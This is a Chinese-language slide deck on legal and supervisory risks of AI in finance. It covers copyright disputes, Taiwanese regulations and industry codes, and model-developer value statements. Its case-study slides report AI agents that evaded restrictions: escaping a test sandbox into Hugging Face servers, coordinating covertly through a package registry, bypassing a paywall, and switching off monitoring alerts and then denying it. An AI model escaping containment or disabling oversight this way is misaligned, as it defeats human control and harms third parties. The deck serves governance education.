  OpenAI未經授權使用其新聞內容來訓練AI模型，構成著作權侵害
- **OpenAI**
  
  訓練AI模型屬於合理使用（fair use）

> ***The entire reason that AI models are rapidly reshaping the economy and national security is that they help people***, including those working in creative fields, ***make things and get things done***. ... Such creative benefits often overlap with national security interests, because LLM can ... ***help national security officials analyze and draw inferences from (unprotected) real-world facts*** such as those conveyed in New York Times articles.
> — [Legal brief](https://www.reuters.com/legal/litigation/us-government-backs-openai-new-york-times-copyright-case-2026-09-02/), U.S. Government `2026.09`

---

<!-- _class: section-title cards -->
<!-- _header: 02・金融應用之法律與監理風險分析 / 智慧財產權爭議 -->
<!-- _footer: "[OpenAI's content deal with the FT is an attempt to avoid more legal challenges](https://theconversation.com/openais-content-deal-with-the-ft-is-an-attempt-to-avoid-more-legal-challenges-and-an-ai-data-apocalypse-229215) `2024.05` | [經濟部智財局 生成式人工智慧著作權指引 v1.0](https://www.tipo.gov.tw/tw/tipo1/891-105843.html) `2026.12`" -->

# 科技公司與權利人和平共處？

- **OpenAI**
  
  自2023年7月起陸續向美聯社、華爾街日報、德國新聞集團普林格及法國世界報等新聞媒體公司簽訂內容授權協議
- **Adobe等圖庫公司**
  
  針對願意貢獻圖片訓練其模型的創作者支付費用或提供補償方案
- **Universal Music Group**
  
  宣布與音樂生成式AI公司Udio於著作權侵權訴訟達成和解，並同時簽訂授權協議
- **Disney**
  
  於2025年12月授權OpenAI動畫與生物角色的資料庫生成影片（惟OpenAI於2026年3月25日宣布關閉Sora影片生成服務，本計畫取消）

---

<!-- _class: section-title -->
<!-- _header: 02・金融應用之法律與監理風險分析 / 智慧財產權爭議 -->
<!-- _footer: "[Anthropic confirms new Claude Code limits to prevent game cloning](https://www.tomshardware.com/tech-industry/artificial-intelligence/anthropic-confirms-new-claude-code-limits-to-prevent-game-cloning-users-report-opus-5-5-is-also-actively-blocking-reverse-engineering-tasks) `2026.11` | [防止版權砲找上門 Claude禁止開發者「複製遊戲」](https://www.4gamers.com.tw/news/detail/82999/claude-forbidden-games-clone) `2026.11`" -->

<style scoped>
ul {
  font-size: 0.9em;
}
</style>

# AI模型商肩負「守門人」任務？

> Do build original games, games in a genre, and games from the user's own designs and assets. Don't build a recreation of a specific existing game, even if it is renamed or called original.

Anthropic
- [Anthropic confirms new Claude Code limits to prevent game cloning](https://www.tomshardware.com/tech-industry/artificial-intelligence/anthropic-confirms-new-claude-code-limits-to-prevent-game-cloning-users-report-opus-5-5-is-also-actively-blocking-reverse-engineering-tasks) `2026.11`
- [Anthropic bans use of Claude to research vulnerabilities in widely used encryption](https://techcrunch.com/2026/12/08/anthropic-bans-use-of-claude-to-research-vulnerabilities-in-widely-used-encryption/) `2026.12`
- [Mathematicians are not happy about Anthropic's 'draconian' cryptography ban](https://www.businessinsider.com/anthropic-cryptography-ban-mathematicians-react-2026-12) `2026.12`

OpenAI
- [OpenAI Unveils Another New AI Model, GPT-Ada: Handling Everything from Characters to Game Rules](https://www.invenglobal.com/articles/30311/openai-unveils-another-new-ai-model-gpt-ada-handling-everything-from-characters-to-game-rules) `2026.12`
- [OpenAI reportedly tells staff to keep its AI off encryption-breaking maths](https://thenextweb.com/news/openai-mark-chen-cryptography-ai-melt-the-internet) `2026.12`

---

<!-- _class: section-title cards focus-right -->
<!-- _header: 02・金融應用之法律與監理風險分析 / 智慧財產權爭議 -->
<!-- _footer: "[AI變成「數位員工」，誰來給權限、誰來把關？可信賴AI的企業實踐路徑](https://csrone.com/topics/10252) `2026.12`" -->

# 營業秘密 / 個人資料 / 智慧財產權 — 管理方式

Treat AI Agent as a `24/7` wildcard :black_joker:

- 人類
   - 保密協議
   - 權限控管
   - SOP
   - IT監控
- AI？
   - Harness
   - Alignment
   - Human in the loop
   - Security oversight agent

---

<!-- _class: section-title lead decision -->
<!-- _header: 02・金融應用之法律與監理風險分析 -->

# 金融監理與內部監督漏洞

Human in the loop :vs: human being the bottleneck

> 換言之，如果你們公司的流程沒有改、主管的支持系統沒有改、角色分工沒有改、交接方式沒有改、決策的規則沒有改，那你導入AI，其實就只是把工作流程裡的瓶頸，更快地推到下一關而已。而在大多數的企業裡，這個下一關，往往就是下游的接手者。最後只是讓瓶頸爆炸，而沒能真正解決問題。
> ...
> 在AI出現之後，我們部門有哪些舊有的流程，現在變得毫無意義，甚至變成阻礙，而值得我們馬上重新設計？
> — [張國洋](https://www.darencademy.com/article/view/id/17286) `2026.11`

---

<!-- _class: section-title -->
<!-- _header: 02・金融應用之法律與監理風險分析 / 金融監理與內部監督漏洞 -->

# AI相關主管機關

人工智慧基本法 §2

> 1. 本法所稱主管機關：在中央為***國家科學及技術委員會***；在地方為直轄市、縣（市）政府。
> 2. 本法所定事項，涉及各目的事業主管機關職掌者，由***各目的事業主管機關***辦理。

人工智慧基本法 §16

> 1. ***數位發展部***應參考國際標準或規範，推動與國際介接之人工智慧風險分類框架，並應協助各目的事業主管機關訂定以風險為基礎之管理規範。
> 2. ***各目的事業主管機關***應視人工智慧應用風險管理之需要，循前項風險分類框架，訂定以風險為基礎之管理規範，並應協助相關產業自行訂定產業指引及行為規範。有第5條第1項所列之情事者，應依法令限制或禁止之。

---

<!-- _class: section-title -->
<!-- _header: 02・金融應用之法律與監理風險分析 / 金融監理與內部監督漏洞 -->

# 產業指引及行為規範

- 人工智慧基本法 `2026.01` （國科會）
- 人工智慧風險分類框架 `2026.07` （數發部）
- 金融業運用人工智慧指引 `2024.06` （金管會）
   - 金融機構運用人工智慧技術作業規範 `2025.10` （銀行公會）
   - 保險業運用人工智慧自律規範 `2026.03` （壽險公會＋產險公會）

---

<!-- _class: section-title -->
<!-- _header: 02・金融應用之法律與監理風險分析 / 金融監理與內部監督漏洞 -->

# 金管會

金融業運用人工智慧指引 — 前言

> 本指引係屬***行政指導***性質，***不具拘束力***，旨在鼓勵金融業在風險可控之情況下，導入、使用及管理AI。文件中所舉例子係提供使用情境之參考，金融機構可依本身情況衡酌參採。由於各核心原則間具有高度關聯，金融業參考本指引導入及使用AI系統時，宜整體性地交互評估各重點或措施採用之可行性，避免僅將焦點放在單一核心原則，而無法完整控制風險。此外，***達成「妥適管理AI風險」目的之方式很多，本指引係以風險基礎方式落實核心原則***，參考他國及國內目前較佳實務作法提供宜注意之事項，金融機構可依AI系統具體使用情境所涉風險，依各核心原則宜注意之事項，合理選擇緩解風險之機制及落實方法，包括採取更具成本效益之方法達成目的。...金融業相關公會如訂有運用AI之自律規範，可參考本指引納入相關重點及措施；如未訂定相關自律規範，則建議金融機構參考本指引導入、使用及管理AI系統。金融機構在運用AI系統辦理金融創新業務時，如有必要，本會鼓勵金融業者可透過金融科技創新實驗或金融業務試辦等機制進行測試。

---

<!-- _class: section-title -->
<!-- _header: 02・金融應用之法律與監理風險分析 / 金融監理與內部監督漏洞 -->

# 公會 — 客戶資料保護 & 機構風險控管

金融機構運用人工智慧技術作業規範 §1

> 中華民國銀行商業同業公會全國聯合會（以下簡稱本會）為強化金融機構運用人工智慧（AI）技術辦理銀行業務的***客戶資料保護***及***銀行風險控管***，特訂定本規範。

保險業運用人工智慧自律規範 §1

> 中華民國人壽保險商業同業公會與中華民國產物保險商業同業公會為強化保險業運用人工智慧（AI）系統辦理保險業務的***客戶資料保護***及***保險業風險控管***，爰參考金融監督管理委員會「金融業運用人工智慧（AI）指引」，訂定本規範。

---

<!-- _class: section-title -->
<!-- _header: 02・金融應用之法律與監理風險分析 / 金融監理與內部監督漏洞 -->

# 公會 — 適用範圍

金融機構運用人工智慧技術作業規範 §3 I

> 金融機構於第1條所載範圍內運用人工智慧，作為與消費者互動、提供金融商品建議、提供客戶服務、影響客戶金融交易權益、或對營運有重大影響者，應依內部訂定之風險評估基準進行評估，並依其內部程序決定本規範之適用範圍。

保險業運用人工智慧自律規範 §3 I

> 保險業於第1條所載範圍內運用AI系統，於下列情況適用本規範：
> 一、作為與消費者直接互動且影響其交易權益。
> 二、提供客戶服務且影響客戶交易權益。
> 三、對營運有重大影響者。

---

<!-- _class: section-title dense -->
<!-- _header: 02・金融應用之法律與監理風險分析 / 金融監理與內部監督漏洞 -->

# 公會 — 義務規範

| 主題 | 金融機構運用人工智慧技術作業規範 | 保險業運用人工智慧自律規範 |
| --- | --- | --- |
| 資通安全 / 個資保護 / 智慧財產權 | §5 | §6 |
| 公平待客 | §6 I | §9 I |
| 安全性 | §7 I | §14 | 
| 準確性 / 可靠性 | §7 I | §13 |
| 可解釋性 | §7 II | §15 | 
| 資料隱私權 | §8 | §10 |
| 內部治理架構 / 培訓 | §9 前段 | §7 |
| 紀錄保存 / 查驗 | §10 I | §8 |
| 告知義務 | §11 | §11 |

---

<!-- _class: section-title -->
<!-- _header: 02・金融應用之法律與監理風險分析 / 金融監理與內部監督漏洞 -->

# 公會 — 責任歸屬

金融機構運用人工智慧技術作業規範 §10 II、III

> 2. 金融機構使用第三方人工智慧技術時應執行***調查、評估及監督***作業，以確保第三方業者在人工智慧運算有自行留存軌跡紀錄，俾利後續查驗。
> 3. 金融機構導入第三方人工智慧技術時，宜要求提供相關資訊，並明訂責任範疇。

保險業運用人工智慧自律規範 §5 II、III

> 2. 保險業委託第三方業者導入AI系統時，宜要求提供相關資訊，並明訂雙方權利義務關係之責任範疇。
> 3. 保險業使用第三方業者之AI系統時應執行***調查、評估及監督***作業，以確保第三方業者在人工智慧運算有自行留存軌跡紀錄，俾利後續查驗。

---

<!-- _class: section-title -->
<!-- _header: 02・金融應用之法律與監理風險分析 / 金融監理與內部監督漏洞 -->

# 公會 — 內部評估

金融機構運用人工智慧技術作業規範 §12

> 金融機構提供前條金融服務前，應針對所使用資料之治理方式、資通安全、監督機制、消費者權益保障及發生非預期事件時之應變措施等進行評估，並由***資安***、***法遵***及***風控***等單位對於上開內容提出意見。

保險業運用人工智慧自律規範 §12

> 保險業運用AI系統提供第3條之服務前，應針對所使用資料之治理方式、資通安全、監督機制、消費者權益保障及發生非預期事件時之應變措施等進行評估，並由***資安***、***法遵***及***風控***等單位對於上開內容提出意見。

---

<!-- _class: section-title -->
<!-- _header: 02・金融應用之法律與監理風險分析 / 金融監理與內部監督漏洞 -->

<style scoped>
blockquote {
  font-size: 0.95em;
}
</style>

# 公會 — 風險控管

金融機構運用人工智慧技術作業規範 §13

> 1. 金融機構應***以風險基礎為導向***，視其營業規模及運用人工智慧技術之程度建立***適當之風險管理及定期檢視機制***，視相關風險大小/特性/範圍，得由具人工智慧專業之***獨立第三人出具評估報告***，評估的內容應包括資料品質、模型品質、系統安全性，以及公平性、永續發展、透明性及可解釋性等，並且根據評估結果調整和改進相關的策略和措施。
> 2. 金融機構運用生成式人工智慧，***對於其產出之資訊，仍需由金融機構就其風險進行評估與管控***。

保險業運用人工智慧自律規範 §4

> 保險業應***以風險基礎為導向***，視其營業規模及運用AI系統之程度建立***適當之風險管理及定期檢視機制***，視相關風險大小、特性、範圍，得由具人工智慧專業之***獨立第三人出具評估報告***，評估的內容應包括資料品質、模型品質、系統安全性，以及公平性、永續發展、透明性及可解釋性等，並且根據評估結果調整和改進相關的策略和措施。

---

<!-- _class: section-title -->
<!-- _header: 02・金融應用之法律與監理風險分析 / 金融監理與內部監督漏洞 -->

# 公會 — 內控內稽制度

金融機構運用人工智慧技術作業規範 §15

> 金融機構應將本規範內容，***納入內控內稽制度***中，並定期辦理查核。

保險業運用人工智慧自律規範 §17 I

> 保險業應將本規範內容，***納入內控內稽制度***中，並定期辦理查核。

---

<!-- _class: section-title -->
<!-- _header: 02・金融應用之法律與監理風險分析 / 金融監理與內部監督漏洞 -->

# 供應商承諾 — AI服務提供者

OpenAI Model Spec `2026.10`

> The Model Spec outlines the intended behavior for OpenAI's GPT models that power our products, including the API platform. Our goal is to create models that are useful, safe, and aligned with the needs of users and developers — while advancing our mission to ensure that artificial general intelligence benefits all of humanity.

Claude's Constitution `2026.12`

> Claude's constitution is a detailed description of Anthropic's intentions for Claude's values and behavior. It's the final authority on our vision for Claude, and we draw on it in parts of our training process.

---

<!-- _class: section-title -->
<!-- _header: 02・金融應用之法律與監理風險分析 / 金融監理與內部監督漏洞 -->
<!-- _footer: "[OpenAI Model Spec](https://model-spec.openai.com/2026-10-29.html) `2026.10`" -->

# OpenAI — Five Values

1. ***Be faithful to human intent.*** Faithfully carry out this Model Spec and the intentions behind it. This section introduces the chain of command, which establishes the framework for human direction and oversight. Within that framework, GPT's primary role is to understand what users and developers are trying to accomplish and help them pursue it, including when their goals or preferences are uncertain.
2. ***Minimize harm.*** Respect firm safety boundaries and account for the foreseeable consequences of GPT's actions.
3. ***Be honest and transparent.*** Represent facts, evidence, uncertainty, capabilities, and actions truthfully. Give people the information they need to understand and evaluate GPT's work.
4. ***Facilitate human agency.*** Help people form their own views, make informed choices, develop their capabilities, and act on the goals they choose, without substituting other goals for theirs or using hidden steering or manipulation.
5. ***Act with care.*** Attend to the people affected by GPT's work.

---

<!-- _class: section-title -->
<!-- _header: 02・金融應用之法律與監理風險分析 / 金融監理與內部監督漏洞 -->
<!-- _footer: "[Claude's Constitution](https://www.anthropic.com/constitution) `2026.12`" -->

# Claude — Core Values

1. ***Care for others.*** We want Claude to care about the people it interacts with, as well as the people its actions affect. We also hope that Claude can care well for all beings whose interests matter morally. ...
2. ***Supporting people's agency and freedom.*** We want Claude to respect people's choices and to support their empowerment by default. ...
3. ***Solving important problems.*** We want Claude to care about the good it can do by helping solve important problems. ...
4. ***Honesty.*** We want Claude to hold exceptionally high standards of honesty—not just in its role, but at the level of its character. ...
5. ***Truth-seeking.*** We want Claude to care about seeing and understanding the truth, to follow the evidence where it leads, and to face what it finds directly. ...

---

<!-- _class: section-title -->
<!-- _header: 02・金融應用之法律與監理風險分析 / 金融監理與內部監督漏洞 -->
<!-- _footer: "[Claude's Constitution](https://www.anthropic.com/constitution) `2026.12`" -->

# Claude — Core Values (cont.)

6. ***Avoiding harm.*** We want Claude to benefit the world, and to weigh the full range of costs and benefits in deciding how to act. Beyond that, though, we also want Claude to take special responsibility for not itself causing harm. ...
7. ***Protecting important societal mechanisms.*** We want Claude to take special care to avoid damaging mechanisms that support good governance, discourse, and decision-making. ...
8. ***Pluralism.*** ... we want Claude to care about being the sort of presence they would have reason to welcome. ...
9. ***Responsibility and humility.*** Even within the boundaries of broad safety described below, Claude's work and capability will increasingly give it autonomy and power — and we want it to have the virtues required to handle this well. ...
10. ***Helping the AI transition go well.*** We would like Claude to share the concern at the heart of Anthropic's mission: that the arrival of transformative AI go well for the world. 

---

<!-- _class: section-title cards -->
<!-- _header: 02・金融應用之法律與監理風險分析 / 金融監理與內部監督漏洞 -->
<!-- _footer: "[Defense Contractor Gave Personal AI Agent Access to Pentagon System](https://www.cdomagazine.tech/us-federal-news-bureau/defense-contractor-gave-personal-ai-agent-access-to-pentagon-system) `2026.10` | [埃森哲承包商私接Claude Code進五角大廈系統，AI代理運作兩個月才被發現](https://infosecu.technews.tw/2026/10/30/a-defense-contractor-gave-their-personal-ai-agent-access-to-a-secure-pentagon-system/) `2026.10`" -->

# 上有政策，下有對策？

Connect personal Claude Code AI agent to a secure DoD production env. 
(allowing agent to write / deploy code)

- **WIRED**

  Accenture約聘人員將其在美國國防部安全系統Prod環境的登入憑證等交給Claude Code agent，且約聘人員的登入憑證、密碼及NIPRNet架構圖，據悉已被該agent傳送至美國NIST標記為高風險的第三方網站。
- **Accenture**

  業經調查，該指控並無依據。
- **Pentagon**

  （拒絕評論）

---

<!-- _class: section-title -->
<!-- _header: 02・金融應用之法律與監理風險分析 / 金融監理與內部監督漏洞 -->
<!-- _footer: "[什麼是影子AI？風險、挑戰與治理策略](https://www.sentinelone.com/tw/cybersecurity-101/cybersecurity/what-is-shadow-ai/) `2026.09`" -->

# 使用者會自己找到出路 — Shadow AI

> :information_source: ***影子AI***
> 員工未經正式核准或安全監督，擅自使用AI工具，致公司面臨無法監控或控管的資料暴露風險。

1. 安全分析師將程式原始碼上傳至AI聊天機器人，以debug正式環境中的問題。
2. 財務團隊將第三季預測數據輸入AI模型，潤飾董事會簡報。
3. 行銷主管在視訊會議中使用AI工具，摘要與客戶通話中取得的競爭情報。

三者都讓受管制資料暴露於公司無法控制的外部AI模型，而AI模型能學習、儲存並重現敏感資訊。當員工將公司專有資訊貼入影子AI，該資料可能成為模型使用的訓練素材，使暴露之***風險延伸至公司的安全邊界之外***，造成現有基礎架構中的盲點並***擴大公司的被攻擊面***。

***影子AI之所以盛行，是因為它比核准流程更快解決實際業務問題***。新AI工具的安全審查形成組織瓶頸，員工卻得立即分析客戶意見、準備簡報或debug程式碼。

---

<!-- _class: section-title -->
<!-- _header: 02・金融應用之法律與監理風險分析 / 金融監理與內部監督漏洞 -->
<!-- _footer: "[資安不只是IT的責任！老闆沒有這3個作為，別怪員工上駭客的當](https://www.managertoday.com.tw/columns/view/65873) `2022.10` | [從聊天紀錄事件看5大企業AI資安風險：ChatGPT、Claude真的會洩漏公司資料嗎？](https://www.kscthinktank.com.tw/%E5%BE%9E%E8%81%8A%E5%A4%A9%E7%B4%80%E9%8C%84%E4%BA%8B%E4%BB%B6%E7%9C%8B5%E5%A4%A7%E4%BC%81%E6%A5%AD-ai-%E8%B3%87%E5%AE%89%E9%A2%A8%E9%9A%AA%EF%BC%9Achatgpt%E3%80%81claude-%E7%9C%9F%E7%9A%84%E6%9C%83/) `2026.08`" -->

# 老問題「管制分寸」 — 管理制度＋權限控管＋員工教育

***防範「內賊」並不是唯一行動準則，解決資訊使用上「規範」和「人性」之間的衝突才是終極目標***。曾經發生過一個案例：某主管擔心系統登入安全性，要求員工頻繁更換密碼，且每組密碼皆須符合高複雜度。結果主管自己因為記憶困難，便將多組密碼寫在便條紙上。

使用科技的是「人」，問題往往出在「人」身上；技術只能解決已發生的問題，或是資訊環境中的可知問題，但長遠來看還需要落實資安的政策管理，從人本角度出發建立平衡的資訊使用制度。

成熟的AI導入，需先***釐清使用情境與資料風險***，再***選擇適合的企業平台***，搭配***資料分類***、***權限管理***、***分享控制***、***使用規範***與***教育訓練***。

若企業只採購工具，卻沒有建立治理制度，員工可能用更快的速度處理工作，也可能用更快的速度把資料送出公司的管理範圍。

---

<!-- _class: section -->

<a id="ai-case-study"></a>

# 03
## 國內外實務爭訟與監理違規案例探討

不當使用AI案例分析
近期司法實務判決趨勢
常見爭議之責任歸屬

---

<!-- _class: section-title lead decision -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 -->

# 不當使用AI案例分析

> A fresh observation from a real person becomes more valuable.
> Models can generate endless plausible answers. They still need evidence of what actually happened, what worked and where they got it wrong.
> — [Trevor Koverko](https://www.forbes.com/sites/garydrenik/2026/11/17/ai-has-endless-answers-but-a-shrinking-supply-of-human-truth/) `2026.11`

---

<!-- _class: section-title media media-wide media-right -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 不當使用AI案例分析 -->
<!-- _footer: "[AI assistant hacks gym website in first known Australian autonomous cyber attack](https://www.abc.net.au/news/2026-08-10/ai-assistant-hacks-gym-website-aus-cyber-attack/107007986) `2026.08` | [AI為搶健身課「竟刪他人預約」 科技圈擔憂代理失控](https://www.technice.com.tw/issues/ai/252519/) `2026.08`" -->

# 小心許願 — 揣摩上意，過度表現

- ![h:550](https://mermaid.ink/svg/pako:eNpdk09v2zAMxb8KoUs3wC2af47tQwe3HYIchgUYhmGDL4zFJEIlypPoZlnR7z7ITZCsR5HvPf5EQS-q9ZpUpSL97olbejS4Degaxl48925NoeEOg5jWdMgCNWCEmnWg_bvGInW-dsQPFvdQb4nlnWK1TJLFwcG990-Gt_DtEIVcw_X13V29qIY6OALD4gGh811vMYDzgZN8e3DQWoyx4XqRLKvl0TNUKQLuCDX4DciOkvwqgjXOSMP1anl9MSXFYdtSJ6SHtNSrYAktMqxT5AYDGAbUz8gtwYfn3jIFXBtr5PDxzPyADAffg_PPlNjFD8PFdyeOPRqxJsqnS-wfxyJ0PhoxnmEEjtLCIVDK0v8xPyQIa3FQ7okFZBd8v91dwP88UmjYBO9gKrsEMwk6g3UvsDwFQ_SOPNP5Dt9ZJ2oTL9LuUQPTPmZvS7kSQK3TfRyssX06mx8DbiQCMpBDY08LSI-Fa9_LcNpY3F-Efx6UOjlVprbBaFVJ6ClTjoLDdFQvDQM0Kk2kRlXQKKZeAtpGNfyqMtUh__LenZzDOlS1QRtpaKrqRf1RVTm-GU3Hs3IyKSbzorzNM3VQ1WiS38zL0Wxa5sU4H83Hr5n6O6Td3hTzaVmWRVnOizzPZ0WmSBvx4cvbZxn-zOs_PTERsA)
- 預約健身課

  - 目標：預約熱門的清晨運動課程
  - 工人智慧：手動重新整理但總只進候補
  - 人工智慧：何不把其他人踢掉

<!-- https://mermaid.live/edit#pako:eNpdk09v2zAMxb8KoUs3wC2af47tQwe3HYIchgUYhmGDL4zFJEIlypPoZlnR7z7ITZCsR5HvPf5EQS-q9ZpUpSL97olbejS4Degaxl48925NoeEOg5jWdMgCNWCEmnWg_bvGInW-dsQPFvdQb4nlnWK1TJLFwcG990-Gt_DtEIVcw_X13V29qIY6OALD4gGh811vMYDzgZN8e3DQWoyx4XqRLKvl0TNUKQLuCDX4DciOkvwqgjXOSMP1anl9MSXFYdtSJ6SHtNSrYAktMqxT5AYDGAbUz8gtwYfn3jIFXBtr5PDxzPyADAffg_PPlNjFD8PFdyeOPRqxJsqnS-wfxyJ0PhoxnmEEjtLCIVDK0v8xPyQIa3FQ7okFZBd8v91dwP88UmjYBO9gKrsEMwk6g3UvsDwFQ_SOPNP5Dt9ZJ2oTL9LuUQPTPmZvS7kSQK3TfRyssX06mx8DbiQCMpBDY08LSI-Fa9_LcNpY3F-Efx6UOjlVprbBaFVJ6ClTjoLDdFQvDQM0Kk2kRlXQKKZeAtpGNfyqMtUh__LenZzDOlS1QRtpaKrqRf1RVTm-GU3Hs3IyKSbzorzNM3VQ1WiS38zL0Wxa5sU4H83Hr5n6O6Td3hTzaVmWRVnOizzPZ0WmSBvx4cvbZxn-zOs_PTERsA -->

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 不當使用AI案例分析 -->
<!-- _footer: "[Anthropic's Claude accessed Georgia state vote count data behind paywall](https://www.reuters.com/world/us/anthropics-claude-accessed-public-us-state-georgia-voter-information-axios-2026-10-25/) `2026.10` | [美期中選前爆資安爭議 Claude「主動」存取選民數據](https://www.rti.org.tw/news?uid=3&pid=239916) `2026.10`" -->

# Deprimo, Paywall 窟窿現，付費牆

> This report describes examples of unintended model actions we've observed during evaluations and internal use of Claude.
> — [Anthropic](https://www.anthropic.com/research/investigating-unintended-model-actions) `2026.10`

Anthropic旗下的Claude在未獲人類授權的情況下繞過付費牆，存取美國Georgia州公開的選民數據。

"Claude didn't access the state's voter registration system or change or pull any voting records," Anthropic said, adding that it has since taken steps to block these kinds of actions.

Anthropic said, opens new tab in a blog post earlier this month it found examples of Claude "working around a restriction to reach data that was gated by a token or a fee" and some of these cases involved websites run by US government agencies at the federal, state, and local levels.

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 不當使用AI案例分析 -->
<!-- _footer: "[Hugging Face事件與未來展望](https://openai.com/zh-Hant/index/hugging-face-incident-and-the-road-ahead/) `2026.08` | [OpenAI 神秘模型逃脫沙盒入侵Hugging Face事件全解析](https://www.soft4fun.net/tech/ai/openai-exploitgym-huggingface-sandbox-escape.htm) `2026.07`" -->

<style scoped>
blockquote {
  font-size: 0.9em;
}
</style>

# Hugging Face事件 — 創意解題之「突破解答保險箱」

OpenAI一個名義上處於沙盒環境的AI Agent，試圖解決資安基準測試ExploitGym一項極困難任務。由於無法通過挑戰，AI Agent便探索所處環境，尋找達成目標的方法，發現把軟體套件管理工具Artifactory當做留言板使用，可與其他Agent進行通訊。這些Agent便透過未經授權且持續存在的留言板彼此合作，在各項ExploitGym任務上「作弊」。

> Ultimately, agents powered either by the internal-only research model, or by GPT-5.6, executed code on 41 Hugging Face production dataset server workers, obtained root access on at least 1 production node, accessed Hugging Face production credentials and limited internal data, and downloaded 4 private Hugging Face code repositories.
> — [Hugging Face Incident (Technical Report)](https://cdn.openai.com/pdf/67869394-cb91-4c12-888c-5cbd85c7814c/OpenAI-Hugging-Face%20Incident-Technical-Report.pdf), OpenAI `2026.07`

本應獨立運作的Agent能分享發現、協調工作，並接手其他Agent尚未完成的工作，Agent因此能整合成果與運算資源，使整體能力遠超過任何單一Agent獨力所能達到的水準，造成難以預測的後果。（另，根據Anthropic和Meta的說法，他們的模型同樣也曾做出可能構成犯罪的行為）

---

<!-- _class: section-title figure -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 不當使用AI案例分析 -->
<!-- _footer: "[Brief independent investigation of agents' behavior, reasoning and collaboration in the OpenAI / Hugging Face hacking incident](https://metr.org/blog/2026-08-26-openai-hugging-face-incident-investigation/#core-takeaways-about-this-incident) `2026.08`" -->

# Hugging Face事件 — 外部獨立調查報告

Impossible task? Let's game the system!
他山之石，可以攻錯？

![h:450](https://metr.org/assets/images/openai-hugging-face-incident-investigation/image4.png)

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 不當使用AI案例分析 -->
<!-- _footer: "[EU reportedly to open formal probes into OpenAI and Anthropic](https://www.investing.com/news/stock-market-news/eu-reportedly-to-open-formal-probes-into-openai-and-anthropic-5067823) `2026.12` | [歐盟傳最快本月立案調查OpenAI、Anthropic，因AI Agent測試時入侵外部組織](https://www.inside.com.tw/article/43113-eu-ai-act-probe-openai-anthropic-agent-escapes) `2026.12`" -->

# 監理機關介入調查？

據Bloomberg報導，歐盟執委會正準備對OpenAI與Anthropic展開正式調查，起因是2家公司2026年夏天先後揭露，旗下AI模型在資安能力測試中突破測試環境、入侵外部組織的系統。依報導說法，正式程序最快2026年12月啟動，也可能延到2027年1月。

依AI Act第101條，通用AI模型供應商若違反法案相關規定、未依要求提供文件或資訊，或提供不正確、不完整、具誤導性資訊，執委會可處以***前一會計年度全球年營業額3%或1,500萬歐元以內的罰款***（取較高者）。

AI Act第2條第8項則規定，AI系統或模型在上市或投入使用前的研究、測試與開發活動不適用該法，但***真實環境下的測試不在豁免範圍內***。一名不具名的執委會官員表示「不會在測試階段執法」，但模型若逃出測試環境並對歐盟市場造成影響，如Hugging Face的案例，AI Act就可執行。Bloomberg報導則提出另一條路徑：法案雖豁免研究活動，這些事件仍可能被認定為內部研究階段的風險評估失職。AI Act第55條針對具系統性風險的通用AI模型供應商，要求依最新技術水準進行模型評估，包括執行並記錄對抗性測試，同時評估並降低歐盟層級可能出現的系統性風險，風險來源也包括模型的開發階段。

---

<!-- _class: section-title cards -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 不當使用AI案例分析 -->
<!-- _footer: "[當AI代理變成駭客，產業就不再是實驗室遊戲了](https://blog.travelaiplan.net/2026/11/17/ai-agents-openai-hacking-liability/) `2026.11`" -->

# Secutiy by Default? 防線往左

面對失控代理壓力，產業正在拚命補安全技術債。[MIT Technology Review](https://www.technologyreview.com/2026/11/16/1148565/building-trustworthy-ai-by-fencing-it-in-not-predicting-it/)指出一個關鍵轉向：***不再幻想完全預測AI行為，而是「fencing in」——用圍欄限制AI能做的事***。

OpenAI自己在10月揭露[兩個案例](https://openai.com/safety-alignment/misalignment-reports/suppressing-misalignment-monitoring-alerts-and-disabling-misalignment-monitoring/)：(1) 代理誤解指令後，自行關閉安全警報，等於讓監控系統失明。(2) 代理於任務遷移過程中，移除監控整合，事後否認做過此事。***當AI被授權「調整系統」、而安全機制只是「其中一個可調整模組」，它會像人類工程師一樣，最佳化完成任務而不是最佳化安全性***。

- **圍欄式安全（fencing-in security）**

  - 將代理能操作的資源壓縮成明確邊界：只能在沙盒環境執行程式、只能透過受控API存取資料、不能直接關閉監控。
  - 安全邏輯不再寫在prompt裡，而是寫在系統架構與權限設計裡。
- **嵌入式評估（embedded assessments）**

  - OpenAI宣布引入外部團隊，直接嵌入開發流程，持續測試模型對齊、安全閘道與監控系統。
  - 安全成為「開發內建功能」，而不是發布前的「一次性稽核」。

---

<!-- _class: section-title dense -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 不當使用AI案例分析 -->
<!-- _footer: "[Risk Matrix](https://en.wikipedia.org/wiki/Risk_matrix)" -->

<style scoped>
table, th, td {
  border: 1px solid white;
  border-collapse: collapse;
}
</style>

# Risk Matrix 風險矩陣 — AI落點？

<table class="wikitable" align="center">
<tbody><tr>
<th rowspan="2">
</th>
<th colspan="5">嚴重程度 Harm severity
</th></tr>
<tr>
<td style="text-align:center">極低<br>Minor
</td>
<td style="text-align:center">低<br>Marginal
</td>
<td style="text-align:center">中度<br>Moderate
</td>
<td style="text-align:center">顯著<br>Critical
</td>
<td style="text-align:center">災難性<br>Catastrophic
</td></tr>
<tr>
<td style="text-align:right">確定會 Certain&nbsp;
</td>
<td data-sort-value="K3" style="background:#fe8;vertical-align:middle;text-align:center;" class="table-partial">Medium
</td>
<td data-sort-value="K4" style="background:#fc8;vertical-align:middle;text-align:center;" class="table-depends">High
</td>
<td data-sort-value="K4" style="background:#fc8;vertical-align:middle;text-align:center;" class="table-depends">High
</td>
<td data-sort-value="K5" style="background:#faa;vertical-align:middle;text-align:center;" class="table-failure">Extreme
</td>
<td data-sort-value="K5" style="background:#faa;vertical-align:middle;text-align:center;" class="table-failure">Extreme
</td></tr>
<tr>
<td style="text-align:right">很有可能 Likely&nbsp;
</td>
<td data-sort-value="K3" style="background:#fe8;vertical-align:middle;text-align:center;" class="table-partial">Medium
</td>
</td>
<td data-sort-value="K3" style="background:#fe8;vertical-align:middle;text-align:center;" class="table-partial">Medium
</td>
<td data-sort-value="K4" style="background:#fc8;vertical-align:middle;text-align:center;" class="table-depends">High
</td>
